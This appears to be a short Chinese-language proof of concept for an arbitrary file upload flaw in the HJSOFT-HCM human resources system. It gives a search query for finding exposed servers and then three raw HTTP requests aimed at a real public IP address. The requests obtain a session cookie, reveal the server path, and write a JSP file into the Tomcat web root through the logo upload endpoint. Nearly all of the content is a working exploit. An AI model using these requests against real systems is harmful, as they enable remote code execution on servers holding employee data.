```
app="HJSOFT-HCM"
```

- 获取cookie
```
/module/system/qrcard/mobilewrite/qrcardmain.jsp
```
![](images/CleanShot2024-11-21at13.22.42@2x.png)
```
GET /module/system/qrcard/mobilewrite/qrcardmain.jsp HTTP/1.1
Host: 117.88.102.250:8868
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Connection: close
Cache-Control: max-age=0


```

- 获取绝对路径
```
GET /sys/cms/uploadLogo.do?b_upload HTTP/1.1
Host: 117.88.102.250:8868
Cookie: JSESSIONID=A39C22299C4522FF6A6DAD2751A3C2D2
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Connection: close
Cache-Control: max-age=0


```
![](images/CleanShot2024-11-21at13.24.21@2x.png)

- 上传文件
```
POST /sys/cms/uploadLogo.do?b_upload HTTP/1.1
Host: 117.88.102.250:8868
Cookie: JSESSIONID=A39C22299C4522FF6A6DAD2751A3C2D2
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36
Connection: close
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary4CwjGd185wk4uYSy
Content-Length: 344

------WebKitFormBoundary4CwjGd185wk4uYSy
Content-Disposition: form-data; name="path"

E~3a~5capache~2dtomcat~2d~39~2e~30~2e~34~33~5cwebapps~5cROOT~5cimages~5c11.jsp
------WebKitFormBoundary4CwjGd185wk4uYSy
Content-Disposition: form-data; name="logofile"; filename=""

<%out.println("123");%>
------WebKitFormBoundary4CwjGd185wk4uYSy--

```
![](images/CleanShot2024-11-21at13.25.23@2x.png)

![](images/CleanShot2024-11-21at13.25.36@2x.png)
